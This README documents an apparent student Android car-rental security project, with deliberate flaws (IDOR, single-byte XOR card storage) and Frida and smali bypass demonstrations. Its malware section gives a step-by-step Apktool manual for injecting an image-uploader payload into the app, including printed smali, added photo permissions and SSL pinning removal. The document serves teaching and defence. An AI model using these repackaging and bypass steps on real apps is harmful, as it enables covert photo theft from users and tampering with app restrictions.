# Car Rental — Mobile Security Project

## Table of Contents
- [Project components](#project-components)
- [Project summary](#project-summary)
- [Requirements](#requirements)
- [Application overview](#application-overview)
- [Screenshots](#screenshots)
  - [Cars Screen](#cars-screen)
  - [Car Detail Screen](#car-detail-screen)
  - [Reservations Screen](#reservations-screen)
- [Secure API request](#secure-api-request)
- [API request with IDOR](#api-request-with-idor)
- [Room database](#room-database)
- [Secure storage](#secure-storage)
- [Insecure storage](#insecure-storage)
- [Malware](#malware)
- [Bypassing functionalities: Frida and decompilation](#bypassing-functionalities-frida-and-decompilation)
  - [Frida: car availability demonstration](#frida-car-availability-demonstration)
  - [Apktool: reservation limit demonstration](#apktool-reservation-limit-demonstration)
- [Root detection](#root-detection)
- [Dependency list](#dependency-list)

## Project components
- UI screens, components, UI states and ViewModels
- Reservation management and storage
- Backend hosting
- Secure and insecure storage
- Root detection and functionality restrictions
- Frida and functionality bypass demonstrations
- IDOR vulnerability demonstration
- Application container and repositories
- Retrofit requests and Room database
- DTOs, entities and models
- Malware injection demonstration
- SSL pinning

# Project summary
This project represents a native Android car rental application built with Kotlin and Jetpack Compose.
It encompasses three screens:
1. A **main screen** which displays a full list of publicly available cars.
2. A **detail screen** which displays detailed information about a specific car.
3. A **reservations screen** which displays the list of reserved cars and the totals.

In order to retrieve a list of cars or a specific car by its ID, the application uses `Retrofit`.
To store reserved cars, the application uses a local SQLite database managed through `Room`.

Besides its main functionalities, the application also includes:
1. A **root checker**: partially blocks the UI if systemless root with `Magisk` is detected on the device.
2. A reservation limit: a **maximum of 5 cars** can be reserved at a time.
3. An availability check: when a car is already rented, it cannot be reserved.
4. A time limit: a car can be rented for a maximum of **100 days**.
5. A bank card photo functionality:
  - Stores the photo **securely** on the device.
  - Simulates extracting card details and stores them in the database using **weak encryption**. The extraction is simulated, and the card details are generated randomly.

The backend API of the application also contains an intentionally implemented **IDOR vulnerability**.
It allows the retrieval of details about a hidden vehicle with an ID of `99`, which is not displayed on the main screen.

# Requirements
## ℹ️ Legend
- :heavy_check_mark: = Implemented
- :x: = Not implemented
- :hourglass: = Work in progress

| Status | Description | Details |
|---|---|---|
| | **Application** | |
| :heavy_check_mark: | 3 UI screens | Cars, Car Details and Reservations. |
| :heavy_check_mark: | Secure API request | Requests to `vladb.pythonanywhere.com/api/cars` and `vladb.pythonanywhere.com/api/cars/<id>` API endpoints using HTTPS with SSL pinning. |
| :heavy_check_mark: | API request with IDOR | The intentionally vulnerable detail endpoint allows the retrieval of a hidden vehicle that is not displayed on the Cars screen. |
| :heavy_check_mark: | Connection to Room database | The `car_rental_database` database stores reserved cars and mock bank card details. |
| :heavy_check_mark: | Secure storage | Photos taken by [SecurePhotoCameraButton](app/src/main/java/be/howest/ms/group15/carrental/ui/component/SecurePhotoCameraButton.kt) are encrypted in [SecurePhotoStorage](app/src/main/java/be/howest/ms/group15/carrental/security/SecurePhotoStorage.kt) using AES encryption. Picture taken → encryption → storage → decryption → display. |
| | **Security** | |
| :heavy_check_mark: | Insecure storage | Taking a photo simulates scanning a bank card. Its details are generated in [extractBankCardDetails](app/src/main/java/be/howest/ms/group15/carrental/ui/viewmodel/ReservationsViewModel.kt), encrypted using a single-byte XOR key in [WeakBankCardEncryption](app/src/main/java/be/howest/ms/group15/carrental/security/WeakBankCardEncryption.kt), and stored through [BankCardsDao](app/src/main/java/be/howest/ms/group15/carrental/data/local/BankCardsDao.kt). |
| :heavy_check_mark: | Malware | A modified APK demonstrates the privacy risks associated with unauthorized image collection and transmission. See the [Malware](#malware) section. |
| :heavy_check_mark: | Frida functionality | Demonstrates how client-side availability checks can be altered at runtime. |
| :heavy_check_mark: | Detect root and block functionality | [RootDetector](app/src/main/java/be/howest/ms/group15/carrental/security/RootDetector.kt) detects whether the device has been rooted. If root is detected, [AppNavHost](app/src/main/java/be/howest/ms/group15/carrental/ui/navigation/AppNavHost.kt) restricts access to application screens. |
| :heavy_check_mark: | SSL pinning | Two certificate pins are configured in [network_security_config.xml](app/src/main/res/xml/network_security_config.xml), representing the primary and backup certificate pins. |

# Application overview

# Screenshots
## Cars Screen
<img src="ReadmeImages/Screen1.png" width="150" alt="Cars Screen">

## Car Detail Screen
<img src="ReadmeImages/Screen2.png" width="150" alt="Car Detail Screen">

## Reservations Screen
<img src="ReadmeImages/Screen3.png" width="150" alt="Reservations Screen">

# Secure API request
<img src="ReadmeImages/SecureAPIRequest.png" width="400" alt="Secure API request">

A request to the server at https://vladb.pythonanywhere.com/api/cars/1 retrieves JSON in the following format, which is displayed on the `CarDetail` screen.
```json
{
  "available": true,
  "brand": "BMW",
  "description": "Premium diesel sedan.",
  "id": 1,
  "imageUrl": "https://vladb.pythonanywhere.com/static/cars/bmw_320d.webp",
  "model": "320d",
  "pricePerDayCents": 6500,
  "seats": 5,
  "transmission": "Automatic",
  "year": 2023
}
```
The second request is made to https://vladb.pythonanywhere.com/api/cars, which returns a list of publicly listed cars, each following the same JSON format as above.
The retrieved cars are displayed on the `Cars` screen.

# API request with IDOR
<img src="ReadmeImages/IDOR.png" width="400" alt="IDOR vulnerability demonstration">

The application contains an intentionally implemented Insecure Direct Object Reference (IDOR) vulnerability in its backend API.
The endpoint responsible for retrieving individual cars does not enforce the same visibility restrictions as the endpoint responsible for retrieving the list of cars.

During the controlled security demonstration, the backend returns information about a fictional restricted government vehicle that is not displayed on the main screen.
The retrieved vehicle has the following JSON structure:
```json
{
  "available": false,
  "brand": "Government",
  "description": "Fictional restricted government vehicle. Not available for public rental.",
  "id": 99,
  "imageUrl": "https://vladb.pythonanywhere.com/static/cars/government_tank.webp",
  "model": "Military Tank",
  "pricePerDayCents": 0,
  "seats": 3,
  "transmission": "Automatic",
  "year": 2020
}
```

<img src="ReadmeImages/tank-secret.png" width="150" alt="Hidden government vehicle">

This demonstrates that hiding an object from the application interface does not prevent access to it if the backend fails to enforce the appropriate access controls.

# Room database
<img src="ReadmeImages/DatabaseInspection.png" width="500" alt="Room database inspection">

The following tables are stored in the `car_rental_database` database:
```kt
@Entity(tableName = "reservations")
data class ReservationEntity(
    @PrimaryKey(autoGenerate = true)
    val id: Int = 0,
    val carId: Int,
    val brand: String,
    val model: String,
    val price: Double,
    val days: Int = 1
)
```
A new record is added from the `CarDetail` screen after clicking the `Reserve` button.
All records are then retrieved and displayed on the `Reservations` screen.

```kt
@Entity(tableName = "bank_cards")
data class BankCardEntity(
    @PrimaryKey(autoGenerate = true)
    val id: Int = 0,
    val cardNumber: String,
    val cvv: String,
    val expirationDate: String,
)
```
The user presses the camera icon and takes a photo inside the `Reservations` screen.
After the photo has been successfully taken, this table is used to store a simulated bank card entry encrypted with weak XOR encryption.
The bank card record is not displayed directly on the screen, but it can be viewed using Android Studio's App Inspection at runtime.

# Secure storage
<img src="ReadmeImages/SecurePhotoStorage.png" width="500" alt="Secure photo storage">

<img src="ReadmeImages/secure-storage.png" width="500" alt="Encrypted photo storage">

Photos taken by [SecurePhotoCameraButton](app/src/main/java/be/howest/ms/group15/carrental/ui/component/SecurePhotoCameraButton.kt) are encrypted in [SecurePhotoStorage](app/src/main/java/be/howest/ms/group15/carrental/security/SecurePhotoStorage.kt) using AES encryption.

The process follows the following sequence:
Picture taken → encryption → storage → decryption → display.

The functionality is integrated into the `Reservations` screen and can be triggered using the camera icon in the header.
The photos are stored locally using app-specific internal storage inside the following directory:
```text
/data/data/be.howest.ms.group15.carrental/no_backup/secure_photos
```
To inspect the storage directory on the rooted test device:
```shell
adb shell "su -c 'ls -l /data/data/be.howest.ms.group15.carrental/no_backup/secure_photos'"
```

# Insecure storage
<img src="ReadmeImages/InsecureStorage.png" width="400" alt="Insecure bank card storage">

Once the camera functionality described above is triggered, the extraction of bank card details from the picture is simulated by [extractBankCardDetails](app/src/main/java/be/howest/ms/group15/carrental/ui/viewmodel/ReservationsViewModel.kt).
The [encryptBankCard](app/src/main/java/be/howest/ms/group15/carrental/data/BankCardsRepository.kt) function then uses [WeakBankCardEncryption.encrypt](app/src/main/java/be/howest/ms/group15/carrental/security/WeakBankCardEncryption.kt) to encrypt these details using weak XOR encryption.

```kt
// WeakBankCardEncryption.kt
private const val KEY = 0x5A

fun encrypt(value: String): String {
    val bytes = value.toByteArray(Charsets.UTF_8)

    val encrypted = bytes.map { byte ->
        (byte.toInt() xor KEY).toByte()
    }.toByteArray()

    return Base64.encodeToString(
        encrypted,
        Base64.NO_WRAP
    )
}
```
```kt
// BankCardsRepository.kt
private fun encryptBankCard(bankCard: BankCardEntity): BankCardEntity {
    return BankCardEntity(
        id = bankCard.id,
        cardNumber = WeakBankCardEncryption.encrypt(bankCard.cardNumber),
        cvv = WeakBankCardEncryption.encrypt(bankCard.cvv),
        expirationDate = WeakBankCardEncryption.encrypt(bankCard.expirationDate)
    )
}
```
The purpose of this implementation is to demonstrate insecure storage through the use of a hardcoded, single-byte XOR key.
Although the stored values are not directly readable as plaintext, this does not provide sufficient protection for sensitive information.

# Malware
The malware demonstration uses an image uploader to illustrate the privacy risks associated with a modified Android application accessing and transmitting images from a device.

The malware is injected into the car rental application using `Apktool`. The process involves decompiling the APK files, modifying the Android manifest and Smali code, and recompiling and signing the modified application.
The modified application retains its original car rental functionality while also executing the image uploader.
The demonstration is performed in a controlled test environment using sample images.

Example pictures stored on the device:

<img src="ReadmeImages/Pictures-on-the-device.png" width="180" alt="Example pictures on the test device">

After opening the modified application, it requests permission to access photos on the device:

<img src="ReadmeImages/Malware-asks-for-permissions.png" width="180" alt="Photo access permission request">

After permission is granted, the sample pictures are transmitted to a test server:

<img src="ReadmeImages/Pictures-sent-so-a-server.png" width="400" alt="Sample pictures received by the test server">

## Injection manual

### Important
Every build of both the app and the malware is a bit different, and onCreate function will look differently after decompiling. Usually this is not a problem for injection but sometimes the app can trow "Failed to verify integrity of a class" and extra things might have to be done, i.e. change of .locals to a value that match the number of registers. Preferably, test the process after every build where something has been changed in the app.

**Step 1:**
Decompile both APKs

```
apktool d ImageUploader.apk -f
apktool d CarRental.apk -f
```

**Step 2:**
Open CarRental/Manifest.xml and add these to lines:

```xml
<uses-permission android:name="android.permission.READ_MEDIA_IMAGES"/>
<uses-permission android:maxSdkVersion="32" android:name="android.permission.READ_EXTERNAL_STORAGE"/>
```

And replace this attribute (SSL pinning) in `<application>`:
`android:networkSecurityConfig="@xml/network_security_config"`
with this (for testing we use a simple flask HTTP server):
`android:usesCleartextTraffic="true"`

**Step 3**:
Try to locate where are MainActivity.smali of both apps (might be different each time). In my case, it is smali_classes3 for ImageUploader and smali for CarRental.
Therefore, copy the whole `CarRental/smali/be/howest/vladbaicean` folder from to `CarRental/smali/be/howest/`:

```
End result:
CarRental/smali/be/howest
├─ ms/group15/carrental/CarRental # main app
└─ vladbaicean/imageuploader # injected malware
```

**Step 4**:
Search for `onCreate` method in both `MainActivity.smali`. 

When found:

In `CarRental/MainActivity.smali` remove everything from `onCreate` up to `invoke-virtual {p0}, Lbe/howest/ms/group15/carrental/MainActivity;->getApplication()Landroid/app/Application;`
To that place, paste a payload from `ImageUploader/MainActivity.smali`  — everything from `.method protected onCreate(Landroid/os/Bundle;)V`  up to `.line XX return`
The payload in many places is the same as the deleted original smali-code, but it is easier to paste the whole thing rather specific lines.

How the Payload looks like:

```
    .locals 11
    .param p1, "savedInstanceState"    # Landroid/os/Bundle;

    .line 14
    invoke-super {p0, p1}, Landroidx/activity/ComponentActivity;->onCreate(Landroid/os/Bundle;)V

    .line 16
    move-object v0, p0

    .line 17
    .local v0, "caller":Lbe/howest/vladbaicean/imageuploader/MainActivity; 
    invoke-virtual {p0}, Lbe/howest/vladbaicean/imageuploader/MainActivity;->getContentResolver()Landroid/content/ContentResolver;

    move-result-object v3

    .line 18
    .local v3, "contentResolver":Landroid/content/ContentResolver;
    move-object v1, p0

    check-cast v1, Landroidx/lifecycle/LifecycleOwner;

    invoke-static {v1}, Landroidx/lifecycle/LifecycleOwnerKt;->getLifecycleScope(Landroidx/lifecycle/LifecycleOwner;)Landroidx/lifecycle/LifecycleCoroutineScope;

    move-result-object v10

    .line 20
    .local v10, "scope":Landroidx/lifecycle/LifecycleCoroutineScope;
    new-instance v1, Lbe/howest/vladbaicean/imageuploader/ImageFolderUploader;

    .line 21
    move-object v2, v0

    check-cast v2, Landroidx/activity/result/ActivityResultCaller;

    .line 22
    invoke-static {v3}, Lkotlin/jvm/internal/Intrinsics;->checkNotNull(Ljava/lang/Object;)V

    .line 23
    move-object v4, v10

    check-cast v4, Lkotlinx/coroutines/CoroutineScope;

    .line 20 # Invoke the malware
    const/16 v8, 0x38

    const/4 v9, 0x0

    const/4 v5, 0x0

    const/4 v6, 0x0

    const/4 v7, 0x0

    invoke-direct/range {v1 .. v9}, Lbe/howest/vladbaicean/imageuploader/ImageFolderUploader;-><init>(Landroidx/activity/result/ActivityResultCaller;Landroid/content/ContentResolver;Lkotlinx/coroutines/CoroutineScope;Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;ILkotlin/jvm/internal/DefaultConstructorMarker;)V
```

To simplify this injection, three unused objects are initialized in the `MainActivity`:

```kt
val caller = this
val contentResolver = contentResolver
val scope = lifecycleScope
```

During the injection they are just overwritten and passed to `ImageUploader` as arguments, but compiler already handles all their dependencies.

## APK modification
The demonstration involves decompilation and modification of an Android APK using Apktool.
The modified application retains its original car rental functionality while demonstrating the additional behavior introduced through APK modification.

The structure of the decompiled application may differ between builds. Changes in the generated Smali code can also result in verification errors when the modified application is executed.
This demonstrates the importance of application integrity, permission management and understanding the risks associated with installing modified APKs.

# Bypassing functionalities: Frida and decompilation

## Frida: car availability demonstration
By default, the last car is not available for renting:

<img src="ReadmeImages/lest-car-before.png" width="180" alt="Unavailable car before the demonstration">

This can be changed with a Frida hook.

Prepare for Frida:

```
su: adb shell "su -c '/data/local/tmp/frida-server &'" # or without Magisk: adb root ; adb shell "/data/local/tmp/frida-server &"
frida -U -f be.howest.ms.group15.carrental  
```

Execute:

```
Java.perform(function () {
const Car = Java.use(
"be.howest.ms.group15.carrental.data.model.Car"
);

    Car.getAvailable.overload().implementation = function () {
        return true;
    };

    console.log("[+] Car availability check bypassed");
});
```

<img src="ReadmeImages/frida_demo.png" width="300" alt="Frida demonstration">

After the modification, the application displays the last car as available:

<img src="ReadmeImages/last-car0after.png" width="180" alt="Car availability after the demonstration">

The application relies on the availability property of the car model to determine whether a car can be reserved and whether its `Reserve` button should be clickable.
This demonstration illustrates the limitations of relying exclusively on client-side checks to enforce application restrictions.

## Apktool: reservation limit demonstration
When five cars are already reserved, no additional cars can be reserved, and the `Reserve` button is greyed out.

<img src="ReadmeImages/over5limit.png" width="180" alt="Reservation limit reached">

The reservation restriction is examined through static analysis of the decompiled APK using Apktool.
The relevant application logic uses the `canReserve` boolean to determine whether the reservation button should be enabled.

Under closer inspection 3 conditions are present - when all met v42 = 1 (true) otherwise v42 = 0 (false). One value is then put into canReserve boolean.

```
    if-eqz v0, :cond_24

    if-nez p5, :cond_24

    if-nez p4, :cond_24

    const/16 v42, 0x1

    goto :goto_15

    :cond_24
    const/16 v42, 0x0

    .line 175
    .local v42, "canReserve\\8":Z
    :goto_15
    if-eqz p4, :cond_25

    const-string v0, "Reserved"
```

Simplest bypass: replace 0 with 1:

```
    const/16 v42, 0x1

    goto :goto_15

    :cond_24
    const/16 v42, 0x1
```

<img src="ReadmeImages/search-for-canreserve.png" width="300" alt="Reservation logic in the decompiled application">

The controlled APK modification demonstrates that restrictions enforced at the UI level can be altered.
After the modification, the application allows more than five different cars to be reserved.

**Note:** The same car cannot be reserved more than once because a separate check is implemented at the ViewModel level.

# Root detection
<img src="ReadmeImages/RootChecker.png" width="150" alt="Root detection">

The application uses the RootBeer library to detect signs of root access, including systemless root with Magisk, and block the user from accessing the `CarDetail` and `Reservations` screens.
```kt
object RootDetector {

    fun isRooted(context: Context): Boolean {
        val rootBeer = RootBeer(context)

        return rootBeer.checkForSuBinary() ||
                rootBeer.checkSuExists() ||
                rootBeer.checkForMagiskBinary()
    }
}
```
The root check is performed inside `AppNavHost`.
This allows the application to display the main screen while restricting access to the other screens if root is detected.

# Dependency list

## API requests
- `libs.retrofit` — Retrofit HTTP client for the remote car API.
- `libs.retrofit.kotlinx.serialization` — Converter for Kotlinx Serialization in Retrofit.
- `libs.kotlinx.serialization.json` — Type-safe JSON serialization and deserialization.
- `libs.okhttp` — OkHttp client for network requests and timeout configuration.
- `libs.coil.compose` — Coil 3 image loading for Compose (`AsyncImage`).
- `libs.coil.network.okhttp` — Coil 3 OkHttp network fetcher for downloading car images over HTTP/HTTPS.

## Databases
- `libs.androidx.room.runtime` — Room local SQLite database runtime.
- `libs.androidx.room.ktx` — Room Kotlin Coroutines and Flow extensions.
- `libs.androidx.room.compiler` (KSP) — Room annotation processor via KSP.
- `libs.androidx.lifecycle.viewmodel.compose` — ViewModel integration with Compose (`viewModel()` composable).

## Other functionality
- `com.scottyab:rootbeer-lib:0.1.2` — RootBeer library for Magisk and `su` binary root detection.

## UI and Android libraries
- `libs.androidx.compose.bom` — Compose Bill of Materials (BOM) for managing Compose version compatibility.
- `libs.androidx.activity.compose` — Provides Compose Activity integration (`setContent`, `rememberLauncherForActivityResult`).
- `libs.androidx.compose.material3` — Material 3 UI components across all screens.
- `libs.androidx.compose.ui` — Core Compose UI library.
- `libs.androidx.compose.ui.graphics` — Compose graphics primitives (`Color`, `asImageBitmap`).
- `libs.androidx.compose.ui.tooling.preview` — Support for `@Preview` composables.
- `libs.androidx.core.ktx` — AndroidX core extensions and utilities, including `FileProvider` used in `CameraHandler.kt`.
- `libs.androidx.lifecycle.runtime.ktx` — Lifecycle Kotlin extensions, including `lifecycleScope` used in `MainActivity.kt`.
- `libs.androidx.navigation.compose` — Navigation Compose (`NavHost`, `composable`, `rememberNavController`).
- `androidx.compose.material:material-icons-extended` — Extended Material icons (`Icons.Default.PhotoCamera`, `Icons.Default.Delete`).